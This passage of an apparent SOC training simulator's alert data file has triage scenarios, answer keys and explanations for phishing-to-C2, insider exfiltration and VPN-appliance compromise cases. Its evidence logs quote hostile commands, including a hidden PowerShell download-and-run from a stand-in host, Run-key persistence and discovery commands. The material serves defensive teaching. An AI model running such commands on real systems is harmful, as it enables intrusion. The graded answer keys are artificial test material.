From:     "FedFreight Notices" <notices@fedfreight-notices.example>
Subject:  Freight delivery exception - BOL 44721 - action required
User comment: "We don't use FedFreight. Same kind of thing as the invoice in January?"`,
  pivots: [['Message trace', 'Same message ID family, sender and URL as the KST-14001 campaign.'], ['Web proxy', 'No request from dlang or KST-FIN-WS-014 to fedfreight-notices.example.']],
  links: [{ label: 'Compare dlang\'s copy in Kestrel Header Analyzer', tool: 'mailhdr', scenario: 'w14-shift1-fedfreight' }, { label: 'Did dlang click? Search the proxy', tool: 'search', q: 'index=proxy user=dlang earliest="04/12/2027:00:00:00" latest="04/13/2027:00:00:00" | stats count BY dest_host, action', datasets: ['w14-kst-proxy-2027-04-12'] }],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1566.002', 'T1566'], escalate: false },
  explain: 'The email really is phishing, so this is a true positive, but dlang did not click and nothing ran on his host. It is a duplicate view of the KST-14001 campaign: link it as a child of the parent ticket, close it at P3, and thank dlang. Reports like this are how a SOC finds campaigns early, so the thank-you matters. No separate escalation: the parent incident is already with Tier 2.'
},
{
  id: 'KST-14003', set: 'w14-shift1', time: '2027-04-12 08:33 CDT', source: 'EDR', toolSeverity: 'High',
  title: 'Script host launched from a ZIP in a temp folder spawned hidden PowerShell',
  context: [['User', 'pgibson (Finance, accounts payable)'], ['Host', 'KST-FIN-WS-022 (Windows 11, 10.10.20.83)'], ['Asset criticality', 'High (finance workstation)']],
  evidence: `08:33:12  explorer.exe -> wscript.exe "C:\\Users\\pgibson\\AppData\\Local\\Temp\\Temp1_BOL_44721.zip\\BOL_44721.js"
08:33:40  wscript.exe -> powershell.exe -nop -w hidden -c "iwr https://cdn-telemetry.test/s/ofx.bin -OutFile $env:APPDATA\\Ofx\\ofxsync.dll; rundll32.exe $env:APPDATA\\Ofx\\ofxsync.dll,DllRegisterServer"
08:33:41  File created: C:\\Users\\pgibson\\AppData\\Roaming\\Ofx\\ofxsync.dll (unsigned, 412 KB)
SHA256 ofxsync.dll: 9c41e0d27a6b3f58c1e2a77d904b5e6f31d8a0c2e9f47b16d55a3e08c7b2f914`,
  pivots: [['Email gateway', 'pgibson received the KST-14001 campaign message at 08:04 and clicked the link at 08:31.'], ['Web proxy', 'BOL_44721.zip downloaded at 08:31:09 CDT; ofx.bin fetched from cdn-telemetry.test at 08:33:40 CDT.'], ['Hash reputation', 'SHA256 not previously seen by any public sandbox.']],
  links: [{ label: 'Open KST-FIN-WS-022 in Kestrel EDR', tool: 'edr', scenario: 'w14-shift1-ofx', view: 'host', host: 'KST-FIN-WS-022', tab: 'tree' }, { label: 'Search the proxy for the payload download', tool: 'search', q: 'index=proxy src_ip=10.10.20.83 dest_host="cdn-telemetry.test" method=GET | table _time, user, url, bytes_in, user_agent', datasets: ['w14-kst-proxy-2027-04-12'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1059.007', 'T1204.002', 'T1059.001', 'T1059'], escalate: true },
  explain: 'A JavaScript file opened from inside a ZIP ran in wscript.exe, which launched hidden PowerShell to download an unsigned DLL. That is confirmed malicious execution on a finance workstation: true positive, P2, escalate and request isolation. T1059.007 (JavaScript) is the first execution step; T1204.002 (the user opened the file) and T1059.001 (the PowerShell download) are also correct. This is the earliest execution evidence on patient zero.'
},
{
  id: 'KST-14004', set: 'w14-shift1', time: '2027-04-12 10:05 CDT', source: 'Splunk analytic (proxy beaconing)', toolSeverity: 'Medium',
  title: 'Periodic outbound connections with low jitter to a new domain',
  context: [['Source', '10.10.20.83 (KST-FIN-WS-022, user pgibson)'], ['Destination', 'cdn-telemetry.test:443 (198.51.100.182)'], ['Asset criticality', 'High (finance workstation)']],
  evidence: `Window:            08:34:20 to 10:04:19 CDT
Connections:       19 (proxy CONNECT, all allowed)
Median gap:        302 s     Std dev of gap: 13 s
Bytes per session: 1,139 to 1,152
Domain first seen at Kestrel: today 08:33; registered 6 days ago
Process (EDR):     rundll32.exe PID 7712`,
  pivots: [['Other hosts', 'No other Kestrel host has resolved or connected to cdn-telemetry.test or 198.51.100.182.'], ['Threat intel', '198.51.100.182 presents a self-signed TLS certificate whose subject is reused across several known loader C2 servers.']],
  links: [{ label: 'Run the beacon analytic in Kestrel Search', tool: 'search', q: 'index=proxy action=allowed method=CONNECT earliest="04/12/2027:00:00:00" latest="04/13/2027:00:00:00" | sort 0 _time | streamstats current=f last(_time) AS prev BY src_ip dest_host | eval gap=_time-prev | stats count avg(gap) AS avg_gap stdev(gap) AS jitter BY src_ip dest_host | where count>10 AND jitter<0.2*avg_gap', datasets: ['w14-kst-proxy-2027-04-12'] }, { label: 'Network events on KST-FIN-WS-022', tool: 'edr', scenario: 'w14-shift1-ofx', view: 'host', host: 'KST-FIN-WS-022', tab: 'network' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1071.001'], escalate: true },
  explain: 'A brand-new domain, a five-minute schedule with low jitter, constant tiny sessions, and the connecting process is the rundll32 that loaded the dropped DLL: this is C2 over HTTPS (T1071.001). It belongs to the same incident as KST-14003. The scope pivot is good news: only one host talks to this C2. True positive, P2, escalate and block the domain and IP at the proxy and firewall.'
},
{
  id: 'KST-14005', set: 'w14-shift1', time: '2027-04-12 07:18 CDT', source: 'Entra ID Protection', toolSeverity: 'Medium',
  title: 'Unfamiliar sign-in properties: kbishop from Chicago',
  context: [['User', 'kbishop@kestrelmfg.example (Sales, regional account manager)'], ['Device', 'KST-LT-0619 (Intune compliant)'], ['Asset criticality', 'Standard']],
  evidence: `07:16 CDT  IP 203.0.113.100   Location: Chicago, US   App: Outlook   MFA: satisfied (Authenticator, number match)
Unfamiliar: IP, ISP (hotel network), city
Device: KST-LT-0619, compliant, same device ID as all prior kbishop sign-ins`,
  pivots: [['Travel', 'HR travel request TR-1182 approved: Pump Expo Chicago, 2027-04-11 to 2027-04-14. Listed in the night-shift handoff.'], ['Other sign-ins', 'No failed sign-ins, no new MFA methods, no inbox rule changes for kbishop.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1078', 'T1078.004'], escalate: false },
  explain: 'The sign-in really was from an unfamiliar city and network, so the detection was right, but it is kbishop on her own compliant laptop with number-matching MFA during approved travel. Benign true positive, P4. Compare week 1\'s impossible-travel alert, which was a false positive because the travel never happened. Note TR-1182 and close.'
},
{
  id: 'KST-14006', set: 'w14-shift1', time: '2027-04-12 09:05 CDT', source: 'Web proxy', toolSeverity: 'Low',
  title: 'Blocked requests to newly registered domain fedfreight-notices.example (3 users)',
  context: [['Users', 'rwhite (Plant 1 shipping), jcarter (Finance), dfrye (Plant 1 shipping)'], ['Hosts', '10.30.12.66, 10.10.20.58, 10.30.12.91'], ['Asset criticality', 'Standard']],
  evidence: `08:47:15  10.30.12.66  rwhite   GET /doc/view?id=44721  403 blocked (newly-registered-domain)
08:52:40  10.10.20.58  jcarter  GET /doc/view?id=44721  403 blocked
09:01:33  10.30.12.91  dfrye    GET /doc/view?id=44721  403 blocked
Category change for fedfreight-notices.example: 08:44:00 CDT`,
  pivots: [['EDR', 'No new processes, script hosts or file writes in Downloads or Temp on the three hosts after the clicks.'], ['Proxy', 'None of the three hosts contacted cdn-telemetry.test.']],
  links: [{ label: 'Search the blocked requests', tool: 'search', q: 'index=proxy dest_host="fedfreight-notices.example" action=blocked | table _time, src_ip, user, url, status, category', datasets: ['w14-kst-proxy-2027-04-12'] }, { label: 'Open jcarter\'s host in Kestrel EDR', tool: 'edr', scenario: 'w14-shift1-ofx', view: 'host', host: 'KST-FIN-WS-019', tab: 'timeline' }],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1204.001', 'T1566.002', 'T1566'], escalate: false },
  explain: 'Three users clicked a malicious link (T1204.001), so this is a true positive, but the proxy blocked every request and EDR shows nothing ran. These are side effects with no impact: link them to the parent incident, close at P3, and ask the users\' managers for a short awareness reminder. The interesting fact is the time: the block only started at 08:44, thirteen minutes after pgibson\'s 08:31 download. That gap belongs in the lessons-learned section.'
},
{
  id: 'KST-14007', set: 'w14-shift1', time: '2027-04-12 08:34 CDT', source: 'EDR', toolSeverity: 'High',
  title: 'Rundll32 loaded an unsigned DLL from AppData; Run key added',
  context: [['User', 'pgibson'], ['Host', 'KST-FIN-WS-022 (10.10.20.83)'], ['Asset criticality', 'High (finance workstation)']],
  evidence: `08:33:52  powershell.exe -> rundll32.exe C:\\Users\\pgibson\\AppData\\Roaming\\Ofx\\ofxsync.dll,DllRegisterServer   (PID 7712)
08:34:05  Registry value set:
          HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OfxSync
          = rundll32.exe "C:\\Users\\pgibson\\AppData\\Roaming\\Ofx\\ofxsync.dll",DllRegisterServer
08:34:20  rundll32.exe (PID 7712) -> web proxy  CONNECT cdn-telemetry.test:443`,
  pivots: [['Storyline', 'Parent powershell.exe is the process from KST-14003, launched by wscript.exe.'], ['File', 'ofxsync.dll has no version information and no signature.']],
  links: [{ label: 'Persistence on KST-FIN-WS-022', tool: 'edr', scenario: 'w14-shift1-ofx', view: 'host', host: 'KST-FIN-WS-022', tab: 'persistence' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1218.011', 'T1547.001'], escalate: true },
  explain: 'The dropped DLL runs inside the signed rundll32.exe (T1218.011) and a Run key makes it start at every logon (T1547.001). Within seconds the same PID opens the first C2 connection. True positive, P2, escalate as a child of the parent incident. Removing the Run key alone is not a fix: Tier 2 will want the host isolated and reimaged.'
},
{
  id: 'KST-14008', set: 'w14-shift1', time: '2027-04-12 10:30 CDT', source: 'Splunk analytic (beaconing)', toolSeverity: 'Medium',
  title: 'Periodic outbound connections with low jitter from a server',
  context: [['Source', 'KST-BKP-01 (10.20.6.10, backup server)'], ['Destination', 'license.backupvendor.example:443'], ['Asset criticality', 'High (backups)']],
  evidence: `Window:            last 24 hours
Connections:       96
Median gap:        900 s    Std dev of gap: 0.4 s
Bytes per session: 2,048 out / 512 in (constant)
Process (EDR):     C:\\Program Files\\BackupVendor\\bin\\licsvc.exe (signed by the backup vendor)`,
  pivots: [['History', 'Same destination every 15 minutes since 2026-06-02, when KST-BKP-01 was built.'], ['Asset inventory', 'KST-BKP-01 record lists "vendor license check to license.backupvendor.example" as expected outbound traffic.']],
  links: [{ label: 'Search KST-BKP-01 in the proxy log', tool: 'search', q: 'index=proxy src_ip=10.20.6.10 earliest="04/12/2027:00:00:00" latest="04/13/2027:00:00:00" | stats count min(_time) AS first max(_time) AS last BY dest_host, user_agent', datasets: ['w14-kst-proxy-2027-04-12'] }, { label: 'Open KST-BKP-01 in Kestrel EDR', tool: 'edr', scenario: 'w14-shift1-ofx', view: 'host', host: 'KST-BKP-01', tab: 'network' }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1071.001'], escalate: false },
  explain: 'The connections are really periodic, so the analytic did its job, but this is the backup vendor\'s signed license service doing exactly what the asset record says, for ten months. Benign true positive, P4. Tuning note: exclude license.backupvendor.example for licsvc.exe on KST-BKP-01 only. Do not exclude the whole host or the whole analytic; the same analytic caught today\'s real beacon.'
},
{
  id: 'KST-14009', set: 'w14-shift1', time: '2027-04-12 07:40 CDT', source: 'DLP (email)', toolSeverity: 'Medium',
  title: 'Payment card numbers detected in outbound email',
  context: [['Sender', 'mreyes (Purchasing)'], ['Recipient', 'orders@castparts-supply.example (approved supplier)'], ['Asset criticality', 'Standard']],
  evidence: `Attachment: PO-55120.xlsx
Rule:       PCI - 16-digit card number (pattern only, no checksum validation)
Matches:    14, all of the form 4410-XXXX-XXXX-XXXX
Sample:     4410-2207-0031-5562, 4410-2207-0031-5579`,
  pivots: [['Luhn check', 'None of the 14 matched numbers pass the Luhn checksum used by real card numbers.'], ['Item master (ERP)', '4410- is the Kestrel part-number prefix for seal kits; all 14 values are valid part numbers on purchase order PO-55120.']],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1048'], escalate: false },
  explain: 'The rule claims card numbers left the company. They did not: the values are Kestrel part numbers that happen to have 16 digits, and none pass the Luhn check. The condition never occurred, so this is a false positive, P4. It is the same tuning problem as the two carried-over DLP tickets in the handoff: enable checksum validation and require a card keyword nearby.'
},
{
  id: 'KST-14010', set: 'w14-shift1', time: '2027-04-12 09:40 CDT', source: 'EDR', toolSeverity: 'Medium',
  title: 'Discovery commands spawned by rundll32',
  context: [['User', 'pgibson (standard user, no admin rights)'], ['Host', 'KST-FIN-WS-022 (10.10.20.83)'], ['Asset criticality', 'High (finance workstation)']],
  evidence: `09:38:02  rundll32.exe (PID 7712) -> cmd.exe /c whoami /all
09:38:15  rundll32.exe (PID 7712) -> cmd.exe /c net group "Domain Admins" /domain
09:38:31  rundll32.exe (PID 7712) -> cmd.exe /c nltest /dclist:corp.kestrelmfg.example
09:38:44  rundll32.exe (PID 7712) -> cmd.exe /c net view \\\\KST-FS-01
(Rule window 09:38 to 09:39 CDT: 4 matching commands. Later children of PID 7712 are in Kestrel EDR.)`,
  pivots: [['Domain controller logs', 'Normal Kerberos activity for pgibson only; no logons by pgibson to any other host.'], ['Process', 'PID 7712 is the rundll32 process from KST-14007.']],
  links: [{ label: 'Storyline of PID 7712', tool: 'edr', scenario: 'w14-shift1-ofx', view: 'host', host: 'KST-FIN-WS-022', tab: 'tree', pid: 7712 }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1087.002', 'T1033', 'T1018', 'T1135'], escalate: true },
  explain: 'The malware is now running discovery: who am I, who are the Domain Admins, where are the domain controllers, what shares does the file server offer. This is the step before lateral movement, so it adds urgency to isolation. No privileged account is involved and no other host has been touched, so it stays P2 as a child of the parent incident. T1087.002 (domain account discovery) is the most specific match; T1033, T1018 and T1135 are also correct.'
}
]);

window.SOC_addAlerts([
  { id: 'w14-shift2', week: 14, title: 'Week 14 Shift 2: insider', note: 'Tuesday 2027-04-13 day shift. Times are CDT (UTC-5). Handle watchlist cases under PB-07.' }
], [
{
  id: 'KST-14011', set: 'w14-shift2', time: '2027-04-13 06:58 CDT', source: 'EDR device control', toolSeverity: 'High',
  title: 'Writes to USB mass storage blocked',
  context: [['User', 'anovak (Engineering, senior design engineer)'], ['Host', 'KST-LT-0552 (Windows 11, 10.10.30.93)'], ['HR flag', 'Departing-employee watchlist: resigned 2027-04-09, last day 2027-04-23']],
  evidence: `06:57:31  USB device connected: SanDisk Ultra 3.2, 256 GB, serial 4C530001230722114385
06:57:48  Write blocked (policy: removable storage read-only)  target E:\\PX\\
06:58:02  Write blocked  E:\\PX\\
06:58:10  Write blocked  E:\\PX\\
06:58:40  Device removed`,
  pivots: [['Device history', 'This USB serial has never been seen on any Kestrel endpoint.'], ['Badge system', 'anovak badged into HQ at 06:38. His usual arrival over the last 90 days is 07:40 to 07:55.']],
  links: [{ label: 'Timeline of KST-LT-0552 in Kestrel EDR', tool: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-LT-0552', tab: 'timeline' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1052.001'], escalate: true },
  explain: 'Device control did its job and nothing was written, but a watchlisted engineer arriving an hour early and trying three times to copy a folder named PX to a never-seen USB drive is an attempted exfiltration (T1052.001). Under PB-07 a blocked attempt is part of the case because it shows intent and tells investigators to look for other channels. True positive, P2, escalate in the restricted case. As the rest of the queue shows, the account found another channel.'
},
{
  id: 'KST-14012', set: 'w14-shift2', time: '2027-04-13 07:04 CDT', source: 'Splunk UEBA', toolSeverity: 'High',
  title: 'Mass file access on KST-FS-01 by a watchlisted user',
  context: [['User', 'KESTREL\\anovak'], ['Source host', 'KST-LT-0552 (10.10.30.93)'], ['Asset criticality', 'Critical (PumpLine-X design data)']],
  evidence: `Share: \\\\KST-FS-01\\Engineering   Path: PumpLine-X\\
Event ID 5145 (ReadData), 06:49:10 to 06:56:52 CDT
UEBA model: files read in 10 minutes > 25 x anovak's daily median (threshold 10 x)
Baseline for anovak on this share: median 38 files per day
Source address: 10.10.30.93 (KST-LT-0552)`,
  pivots: [['Permissions', 'anovak has legitimate read access to PumpLine-X as a member of ENG-PumpLineX-RW.'], ['Peers', 'No other engineer has read more than 120 files from PumpLine-X in a day this quarter.'], ['Not in this alert', 'The exact file count (Kestrel Search, 5145 events) and the process that did the copying (Kestrel EDR, KST-LT-0552).']],
  links: [{ label: 'Count the share reads in Kestrel Search', tool: 'search', q: 'index=wineventlog host=KST-FS-01 EventCode=5145 Account_Name=anovak | stats dc(Relative_Target_Name) AS files_read min(_time) AS first max(_time) AS last BY Source_Address', datasets: ['w14-kst-fs-01-5145-2027-04-13'] }, { label: 'Which process did the copying? Open KST-LT-0552', tool: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-LT-0552', tab: 'tree' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1039', 'T1074.001'], escalate: true },
  explain: 'anovak has access, so nothing here is "unauthorized" in the permission sense, which is exactly why insider cases are hard. What matters is the pattern: the entire PumpLine-X folder (1,146 files, 30 times his normal volume) copied with robocopy into a local folder before 07:00, a week before his last day. Collection from a network share (T1039) and local staging (T1074.001). True positive, P2, escalate in the restricted case and export the 5145 events now.'
},
{
  id: 'KST-14013', set: 'w14-shift2', time: '2027-04-13 07:06 CDT', source: 'Sysmon via Splunk', toolSeverity: 'Medium',
  title: 'Password-protected archive with header encryption created, source folder deleted',
  context: [['User', 'anovak'], ['Host', 'KST-LT-0552 (10.10.30.93)'], ['Asset criticality', 'Critical (PumpLine-X design data)']],
  evidence: `07:02:14  Sysmon 1  powershell.exe -> 7z.exe
  CommandLine (alert field truncated at 48 characters): "C:\\Program Files\\7-Zip\\7z.exe" a -t7z -v1000m ...
07:05:51  Sysmon 11  Q1_timesheet_backup.7z.001, .7z.002, .7z.003 created in C:\\Users\\anovak\\Documents\\
07:06:20 to 07:06:41  Sysmon 23 (FileDelete) burst under C:\\Users\\anovak\\Documents\\px\\ (more than 500 files)`,
  pivots: [['Software inventory', '7-Zip is approved software on engineering laptops.'], ['History', 'No prior 7z.exe use with -p by anovak in 180 days of Sysmon data.']],
  links: [{ label: 'Full command line in Kestrel EDR', tool: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-LT-0552', tab: 'tree' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1560.001', 'T1074.001', 'T1070.004'], escalate: true },
  explain: 'The archive is named like a timesheet backup but its source is the px folder that robocopy filled in KST-14012. A password, header encryption (so even the file names are hidden) and 1,000 MB volumes, followed by deleting the staged copies: this is packaging data for removal (T1560.001) and cleaning up (T1070.004). 7-Zip being approved software does not make this use benign. True positive, P2, escalate in the restricted case.'
},
{
  id: 'KST-14014', set: 'w14-shift2', time: '2027-04-13 07:44 CDT', source: 'CASB', toolSeverity: 'High',
  title: 'Uploads of labeled files to unsanctioned personal cloud storage',
  context: [['User', 'anovak@kestrelmfg.example from KST-LT-0552 (10.10.30.93)'], ['App', 'drive.personalcloud.example (unsanctioned), personal account alex.novak.home'], ['HR flag', 'Departing-employee watchlist']],
  evidence: `Window:    07:13:52 to 07:38:02 CDT
Uploads:   16 attempts, 14 succeeded, 2 failed, about 2.5 GB
Includes:  3 encrypted archive volumes (Q1_timesheet_backup.7z.001 to .003)
           CAD (.SLDPRT, .SLDASM, .SLDDRW), PDF and XLSX files labeled "Kestrel Confidential - Engineering"
           2 files with no label (personal documents)
Full activity: index=casb in Kestrel Search`,
  pivots: [['History', 'First ever upload by anovak to this app from a Kestrel device.'], ['Proxy', 'Same uploads seen as HTTPS POSTs to drive.personalcloud.example from 10.10.30.93 (personal storage is not exempt from TLS inspection).']],
  links: [{ label: 'anovak\'s CASB activity in Kestrel Search', tool: 'search', q: 'index=casb user="anovak@kestrelmfg.example" | table _time, activity, file, size_bytes, label, result', datasets: ['w14-kst-casb-2027-04-13'] }, { label: 'Network events on KST-LT-0552', tool: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-LT-0552', tab: 'network' }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1567.002', 'T1567'], escalate: true },
  explain: 'This is the "move" step: the three archive volumes from KST-14013 plus individually uploaded labeled design files went to a personal account (T1567.002). Data has left Kestrel. Under the Kestrel rule this is P2 (employee to personal storage, no regulated data, no sign of an outside party), escalated in the restricted case. Record the two unlabeled personal files by name only.'
},
{
  id: 'KST-14015', set: 'w14-shift2', time: '2027-04-12 21:58 CDT', source: 'Microsoft 365 audit (Splunk)', toolSeverity: 'Medium',
  title: 'Mass download from SharePoint by a watchlisted user on an unmanaged device',
  context: [['User', 'anovak@kestrelmfg.example'], ['Site', 'kestrelmfg.sharepoint.com/sites/PumpLine-X-Engineering'], ['Note', 'Held by MDR night shift for Kestrel day shift (watchlist case)']],
  evidence: `21:40:12 to 21:55:47 CDT (Mon 2027-04-12)   Operation: FileDownloaded, more than 300 events (threshold 50 per hour)
Client IP:  198.51.100.196 (residential ISP, Kansas City area)
Device:     unmanaged (not Intune enrolled), Windows, Edge
Conditional Access: CA007 "Unmanaged devices: browser only" applied (downloads not restricted)
MFA: satisfied (Authenticator, anovak's registered phone)`,
  pivots: [['Baseline', 'anovak downloads a median of 6 files per day from this site, always from KST-LT-0552.'], ['Sign-in history', 'No previous sign-in by anovak from an unmanaged device.']],
  links: [{ label: 'anovak in Kestrel Identity Admin', tool: 'identity', scenario: 'w14-shift2-anovak', user: 'anovak' }, { label: 'Microsoft 365 audit in Kestrel Search', tool: 'search', q: 'index=cloud sourcetype=o365:management:activity UserId="anovak@kestrelmfg.example" earliest="04/12/2027:00:00:00" latest="04/14/2027:00:00:00" | stats count min(_time) AS first max(_time) AS last BY Operation, ClientIP, IsManagedDevice', datasets: ['w14-kst-m365-audit-2027-04-12-13'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1213.002'], escalate: true },
  explain: 'This is the earliest event in the case: 386 files pulled from the PumpLine-X SharePoint site to a personal computer at home the night before the file server copy. MFA succeeded on his own phone, so this is anovak\'s account behaving very differently, not a stolen password. It is not last week\'s attacker either: his password was reset on 7 April after case KST-IR-2027-0406-01, none of that case\'s indicators appear, and Tuesday\'s activity runs on his laptop while the badge log has him in the building. Data from a SharePoint repository (T1213.002). True positive, P2, escalate in the restricted case. Also record the control gap: browser-only access still allowed downloads.'
},
{
  id: 'KST-14016', set: 'w14-shift2', time: '2027-04-13 08:15 CDT', source: 'DLP (endpoint)', toolSeverity: 'High',
  title: 'Confidential file uploaded to external cloud storage',
  context: [['User', 'mlopez (Engineering, design engineer)'], ['Host', 'KST-ENG-WS-024 (10.10.30.41)'], ['Asset criticality', 'Standard']],
  evidence: `Destination: https://kestrelmfg-my.sharepoint.com/personal/mlopez_kestrelmfg_example/Documents/
File:        PX-400_pump-curve_v3.pdf   Label: Kestrel Confidential - Engineering
Rule:        "Confidential to external cloud storage"  match: *.sharepoint.com (any tenant)`,
  pivots: [['Tenant lookup', 'The destination is Kestrel\'s own Microsoft 365 tenant (kestrelmfg.onmicrosoft.com), mlopez\'s corporate OneDrive.'], ['Role', 'mlopez is on the PumpLine-X team and a member of ENG-PumpLineX-RW.']],
  links: [{ label: 'mlopez\'s uploads in Kestrel Search', tool: 'search', q: 'index=casb user="mlopez@kestrelmfg.example" activity=upload | table _time, app, app_status, instance, file, label, result', datasets: ['w14-kst-casb-2027-04-13'] }, { label: 'Open KST-ENG-WS-024 in Kestrel EDR', tool: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-ENG-WS-024', tab: 'network' }],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1567.002', 'T1567'], escalate: false },
  explain: 'The rule says the file went to external storage. It went to mlopez\'s corporate OneDrive in Kestrel\'s own tenant, which is sanctioned storage. The condition did not happen, so this is a false positive, P4. Tuning: match on tenant ID rather than the *.sharepoint.com suffix, so uploads to other tenants and personal accounts still alert.'
},
{
  id: 'KST-14017', set: 'w14-shift2', time: '2027-04-13 09:30 CDT', source: 'CASB', toolSeverity: 'Medium',
  title: 'Large upload of labeled drawings to a third-party portal',
  context: [['User', 'pshah (Engineering, supplier quality engineer)'], ['Host', 'KST-LT-0402 (10.10.30.62)'], ['App', 'supplier.castparts-supply.example (sanctioned: supplier portal)']],
  evidence: `09:12 to 09:24 CDT  42 uploads, 380 MB
Files:  PX-400_impeller-casting_*.pdf, PX-400_volute-casting_*.STEP
Label:  Kestrel Confidential - Engineering (42 of 42)`,
  pivots: [['Project ticket', 'ENG-PRJ-0412 "PX-400 impeller and volute casting RFQ", approved by the engineering director, lists pshah as owner and castparts-supply as recipient.'], ['Contract', 'Supplier agreement SUP-2026-031 with NDA on file; app is in the CASB sanctioned catalog.']],
  links: [{ label: 'pshah\'s uploads in Kestrel Search', tool: 'search', q: 'index=casb user="pshah@kestrelmfg.example" | stats count sum(size_bytes) AS bytes BY app, app_status, instance, label', datasets: ['w14-kst-casb-2027-04-13'] }, { label: 'Open KST-LT-0402 in Kestrel EDR', tool: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-LT-0402', tab: 'network' }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1567.002', 'T1567'], escalate: false },
  explain: 'Same product, same label, large volume, on the same day as the insider case: it is easy to link this by mistake. But the transfer is covered by an approved project ticket, goes to a sanctioned supplier portal under contract and NDA, and fits pshah\'s role. Benign true positive, P4. Note ENG-PRJ-0412 and close.'
},
{
  id: 'KST-14018', set: 'w14-shift2', time: '2027-04-13 10:10 CDT', source: 'Windows Security log (domain controller)', toolSeverity: 'Medium',
  title: 'Possible brute force: 61 failed logons for svc_scan',
  context: [['Account', 'KESTREL\\svc_scan (vulnerability scanner service account)'], ['Host', 'KST-DC-01'], ['Asset criticality', 'High (service account)']],
  evidence: `Event ID 4625 x 61, 09:00:04 to 10:05:11 CDT
  Logon type 3   Status 0xC000006D   SubStatus 0xC000006A (bad password)
  Source: 10.20.5.40 (KST-VSCAN-01) - all 61 events
Event ID 4740 at 09:05:40: svc_scan locked out (and again after each unlock)`,
  pivots: [['Change calendar', 'CHG-2316: "Rotate svc_scan password", completed Mon 16:00 by adm_jsmith. Task notes: scanner credential not yet updated.'], ['Scanner', 'KST-VSCAN-01 shows authenticated scan jobs failing since 09:00.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1110', 'T1110.001'], escalate: false },
  explain: 'The 61 failed logons really happened, so the rule fired on real activity, but every failure comes from the scanner itself, still using the old password after yesterday\'s planned rotation (CHG-2316). Real failures with an expected, authorized cause: benign true positive, P4, by the Week 1 two-question test (a false positive would mean the failures never occurred, such as a parsing error). Send it to IT operations to finish CHG-2316 by updating the scanner\'s stored credential. A brute force would show many sources or many accounts, not one service using a stale password on a schedule.'
},
{
  id: 'KST-14019', set: 'w14-shift2', time: '2027-04-13 09:00 CDT', source: 'Splunk UEBA', toolSeverity: 'Medium',
  title: 'Mass file deletion on KST-FS-01 by a privileged account',
  context: [['Account', 'KESTREL\\adm_jsmith (IT operations admin)'], ['Source host', 'KST-IT-WS-002'], ['Asset criticality', 'Critical (file server)']],
  evidence: `Event ID 4663 (DELETE) x 8,412, 08:30:02 to 08:55:37 CDT
Path:  \\\\KST-FS-01\\Engineering\\Archive\\2015-2019\\
Baseline for adm_jsmith: no prior deletions in this path`,
  pivots: [['Change calendar', 'CHG-2309: "Engineering archive retention cleanup, 2015-2019 superseded revisions", approved 2027-03-30 by the engineering director and Legal, window today 08:30 to 09:30, owner adm_jsmith.'], ['Backups', 'Full backup of \\\\KST-FS-01\\Engineering verified on KST-BKP-01 at 02:10 today.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1485'], escalate: false },
  explain: 'A privileged account deleting 8,412 engineering files deserves a careful look, especially today. Here the path is the 2015-2019 archive, not PumpLine-X; the change was approved two weeks ago by engineering and Legal; it ran inside its window; and backups were verified. Benign true positive, P4, record CHG-2309. Checking before linking is the point: not every engineering file event today belongs to the insider case.'
}
]);

window.SOC_addAlerts([
  { id: 'w14-shift3', week: 14, title: 'Week 14 Shift 3: emergency vulnerability', note: 'Wednesday 2027-04-14 day shift. Console times are CDT (UTC-5); appliance logs are UTC. CVE-2027-0000 and Ridgeline SecureGate are fictional.' }
], [
{
  id: 'KST-14020', set: 'w14-shift3', time: '2027-04-14 01:54 CDT', source: 'Zeek / Suricata (KST-NSM-01, DMZ tap)', toolSeverity: 'Low',
  title: 'Outbound HTTP from the DMZ VPN appliance to an uncategorized IP',
  context: [['Source', 'KST-VPN-01 (172.16.10.5, DMZ; public 203.0.113.12)'], ['Destination', '192.0.2.177:80 (uncategorized, hosting provider)'], ['Asset criticality', 'Critical (internet-facing, authenticates all remote access)']],
  evidence: `Zeek http.log   2027-04-14T06:53:31Z  172.16.10.5 -> 192.0.2.177:80
  GET /sgd   host=192.0.2.177   user_agent=curl/7.29.0   status=200   resp_body_len=1482752
Zeek files.log  mime_type=application/x-executable (ELF)
Zeek conn.log   duration 1.9 s   orig_bytes 96   resp_bytes 1,483,207
Suricata: no signature match
MDR overnight triage: "Low - possible vendor update check"`,
  pivots: [['Appliance baseline', 'In 90 days of conn.log, KST-VPN-01 has started connections only to updates.ridgeline.example (vendor updates) and to KST-DC-01/02 on 389 (LDAP).'], ['Appliance web log', '192.0.2.177 sent a request to /portal/api/v2/diag/ping at 06:53:30 UTC, one second before this download. Decode it in Kestrel Search.']],
